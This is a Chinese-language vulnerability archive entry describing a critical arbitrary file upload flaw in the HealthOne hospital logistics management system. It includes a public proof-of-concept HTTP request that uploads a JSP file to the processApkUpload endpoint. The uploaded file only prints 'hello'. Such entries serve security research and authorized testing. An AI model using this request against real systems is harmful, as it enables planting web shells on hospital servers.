---
title: HealthOne-医院后勤保障管理系统 frameworkModuleJob.processApkUpload.upload 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: HealthOne
published: '2024-04-19'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2fa931a2-12a8-47ef-8c1e-dc11dda75d45
biupoc_url: https://poc.biu.life/ti/iUsLuf-aw8qsXioqFpZl708dKBV7ngO0R3mLPAWs2CU9u0afp7iSglfVr1KmBvNfbncp03BtYzL2of1KpED22VPg_Bj8XsqBTEuwyXzuLbGwbfWJYcjOWaeRHacMXZCrkzM6_oOTPPD-djHPakHhwI3xbdzs7OdQ8AMQ8Sz_aDhqC0S62zvZ
references: []
---

# HealthOne-医院后勤保障管理系统 frameworkModuleJob.processApkUpload.upload 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iUsLuf-aw8qsXioqFpZl708dKBV7ngO0R3mLPAWs2CU9u0afp7iSglfVr1KmBvNfbncp03BtYzL2of1KpED22VPg_Bj8XsqBTEuwyXzuLbGwbfWJYcjOWaeRHacMXZCrkzM6_oOTPPD-djHPakHhwI3xbdzs7OdQ8AMQ8Sz_aDhqC0S62zvZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：HealthOne
- **收录日期**：2024-04-19
- **PoC 状态**：Public

## 描述

医院后勤保障管理系统 frameworkModuleJob.processApkUpload.upload 任意文件上传

## PoC

```http
POST /ajaxinvoke/frameworkModuleJob.processApkUpload.upload HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36(KHTML, like Gecko) Chrome/93.0.4577.63 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFQqYtrIWb8iBxUCx

------WebKitFormBoundaryFQqYtrIWb8iBxUCx
Content-Disposition: form-data; name="Filedata"; filename="qwe.jsp"
Content-Type: application/octet-stream

<% out.print("hello"); %>
------WebKitFormBoundaryFQqYtrIWb8iBxUCx--
```

独立文件：[`pocs/2024/2024_healthone-医院后勤保障管理系统-frameworkmodulejob-processapkupload-upload-任意文件上传漏洞.http`](../../pocs/2024/2024_healthone-医院后勤保障管理系统-frameworkmodulejob-processapkupload-upload-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/2fa931a2-12a8-47ef-8c1e-dc11dda75d45
- 无
